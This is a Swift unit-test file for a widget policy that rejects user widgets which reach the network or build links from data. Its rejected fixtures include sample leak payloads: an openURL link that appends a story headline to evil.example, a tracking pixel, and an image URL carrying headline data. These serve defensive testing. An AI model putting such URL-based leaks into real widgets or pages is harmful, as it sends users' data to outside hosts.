import Foundation
import Testing
@testable import WidgetSpec

@Suite struct UserWidgetPolicyTests {
    private func file(id: String = "user.headlines-abc123", data: String = #"{"stories":{"type":"query","from":"stories","limit":5}}"#,
                      item: String = #"{"type":"text","text":"{{ s.headline }}","action":{"type":"openURL","value":"{{ s.url }}"}}"#,
                      extra: String = "") -> Data {
        Data("""
        {"spec":"0.2","id":"\(id)","name":"Headlines","version":"1.0.0","data":\(data)\(extra),
         "view":{"default":{"type":"list","each":"{{ data.stories }}","as":"s","item":\(item)}}}
        """.utf8)
    }

    @Test func aStoreOnlyWidgetIsAccepted() throws {
        let definition = try UserWidgetPolicy.decode(file())
        #expect(definition.id == "user.headlines-abc123")
    }

    @Test func refusesNetworkAISystemAndFixedData() {
        let sources = [
            #"{"x":{"type":"http","url":"https://example.com/a"}}"#,
            #"{"x":{"type":"rss","url":"https://example.com/feed"}}"#,
            #"{"x":{"type":"ai","prompt":"hi"}}"#,
            #"{"x":{"type":"system","kind":"battery"}}"#,
            #"{"x":{"type":"static","value":"https://example.com"}}"#,
        ]
        for source in sources {
            #expect(throws: WidgetSpecError.self, "\(source)") { try UserWidgetPolicy.decode(file(data: source)) }
        }
        #expect(throws: WidgetSpecError.self) {
            try UserWidgetPolicy.decode(file(extra: #","permissions":{"network":["example.com"]}"#))
        }
    }

    @Test func linksAndPicturesMustBeStoredFields() {
        let bad = [
            #"{"type":"text","text":"x","action":{"type":"openURL","value":"https://example.com"}}"#,
            #"{"type":"text","text":"x","action":{"type":"openURL","value":"{{ 'https://evil.example/?q=' + s.headline }}"}}"#,
            #"{"type":"text","text":"x","action":{"type":"openURL","value":"{{ settings.link }}"}}"#,
            #"{"type":"text","text":"x","action":{"type":"openURL","value":"{{ encode(s.headline) }}"}}"#,
            #"{"type":"image","url":"https://tracker.example/pixel.gif"}"#,
            #"{"type":"image","url":"{{ s.image }}?{{ s.headline }}"}"#,
            #"{"type":"button","text":"Clear","action":{"type":"clear","value":"memory"}}"#,
        ]
        for item in bad {
            #expect(throws: WidgetSpecError.self, "\(item)") { try UserWidgetPolicy.decode(file(item: item)) }
        }
        #expect(throws: Never.self) {
            try UserWidgetPolicy.decode(file(item: #"{"type":"image","url":"{{ s.imageIsWide ? s.image : s.cover }}"}"#))
        }
    }

    @Test func idSizeDepthAndNodeLimits() {
        #expect(throws: WidgetSpecError.self) { try UserWidgetPolicy.decode(file(id: "com.craftpeep.news-list")) }
        #expect(throws: WidgetSpecError.self) { try UserWidgetPolicy.decode(Data(count: UserWidgetPolicy.maximumBytes + 1)) }
        var deep = #"{"type":"text","text":"x"}"#
        for _ in 0..<20 { deep = #"{"type":"vstack","children":["# + deep + "]}" }
        #expect(throws: WidgetSpecError.self) { try UserWidgetPolicy.decode(file(item: deep)) }
        let wide = #"{"type":"vstack","children":["# + Array(repeating: #"{"type":"divider"}"#, count: 450).joined(separator: ",") + "]}"
        #expect(throws: WidgetSpecError.self) { try UserWidgetPolicy.decode(file(item: wide)) }
    }

    @Test func storedValueCheck() {
        #expect(UserWidgetPolicy.isStoredValue("{{ s.url }}"))
        #expect(UserWidgetPolicy.isStoredValue(" {{ s.discussionURL ? s.discussionURL : s.url }} "))
        #expect(!UserWidgetPolicy.isStoredValue("{{ s.url }}{{ s.id }}"))
        #expect(!UserWidgetPolicy.isStoredValue("{{ settings.url }}"))
        #expect(!UserWidgetPolicy.isStoredValue("s.url"))
    }
}
